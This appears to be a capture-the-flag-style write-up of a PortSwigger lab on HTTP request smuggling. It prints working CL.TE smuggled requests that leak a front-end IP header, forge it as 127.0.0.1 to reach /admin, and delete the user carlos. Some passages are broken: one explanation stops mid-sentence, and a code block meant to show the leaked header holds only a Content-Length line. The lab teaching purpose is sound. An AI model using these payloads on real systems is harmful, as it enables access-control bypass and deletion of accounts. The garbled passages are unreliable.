---
title: "Discovery of Rewriting Through the Front End | PortSwigger"
description: >-
  Discovery of Rewriting Through the Front End notes for PortSwigger Web Security Academy labs, including exploitation workflow, payload testing, Burp Suite validation, and remediation context.
icon: arrow-right-arrow-left
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# Discovery of Rewriting Through the Front End

### Exploiting HTTP Request Smuggling to Reveal Front-end Request Rewriting

{% embed URL="https://portswigger.net/web-security/request-smuggling/exploiting/lab-reveal-front-end-request-rewriting" %}

The site is based on a front-end server and a back-end server. The front-end** does not accept chunked encoding**. /
Access to the admin board  /admin  is reserved for users from **127.0.0.1**. /
Before forwarding requests to the back-end, the front-end ** adds a custom header containing the customer's IP address**. This behavior looks like the classic  X-Forwarded-For, but the header name is different.

The objective is twofold:

1. **Dirce a request** to reveal the name of this header added by the front-end.
2. **Send a smuggled** query containing this header, forcing it to the value  127.0.0.1, to access the admin panel and delete the  carlos  user.

<figure><img src="../../.gitbook/assets/{91212479-6A08-491A-B08C-F60414F719F0}.png" alt=""><figcaption></figcaption></figure>

#### **Behavioral Analysis**

* The field sent in the  search  parameter is returned in the answer, showing that we can use it to observe the effects of our injections.
* Sending:

```http
Content-Length: 5
Transfer-Encoding: chunked

0


```

the request is processed without error (200 OK), which confirms that **the front-end interprets Content-Length**, while **the back-end ignores Transfer-Encoding**.

* When smuggling an additional POST request:

```http
Content-Length: 55
Transfer-Encoding: chunked

0

POST / HTTP/1.1
Content-Length: 13

search=test
```

the excess bytes (here,

* By increasing the Content-Length to 125, the answer exposes the header added by the front-end. /
This header is:

```http
Content-Length: 125
```

<figure><img src="../../.gitbook/assets/{A30B5885-5ECA-440E-81B5-47A7896CDD3A}.png" alt=""><figcaption></figcaption></figure>

<sub>X-KwWCmS-Ip</sub>

<figure><img src="../../.gitbook/assets/{C1551558-F2C6-4118-83E5-CE6AAF1E6933}.png" alt=""><figcaption></figcaption></figure>

#### **Access to the Administration Panel**

By forging a smuggled query that includes this header forced to **127.0.0.1**, you get access to  /admin:

```http
POST / HTTP/1.1
Host: 0a740022030a5b81820ebfb900ae0054.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 85
Transfer-Encoding: chunked

0

POST /admin HTTP/1.1
X-KwWCmS-Ip: 127.0.0.1
Content-Length: 13

search=test
```

<figure><img src="../../.gitbook/assets/{DBE4809D-7FB7-4EA5-A709-436F0FBE375C}.png" alt=""><figcaption></figcaption></figure>

#### **Deletion of the Carlos User**

A second smuggled query allows you to call directly the deleteendpoint:

```http
POST / HTTP/1.1
Host: 0a740022030a5b81820ebfb900ae0054.web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 107
Transfer-Encoding: chunked

0

POST /admin/delete?username=carlos HTTP/1.1
X-KwWCmS-Ip: 127.0.0.1
Content-Length: 13

search=test
```

The  carlos  user is then deleted via the back-end, making it look like an authorized internal request.
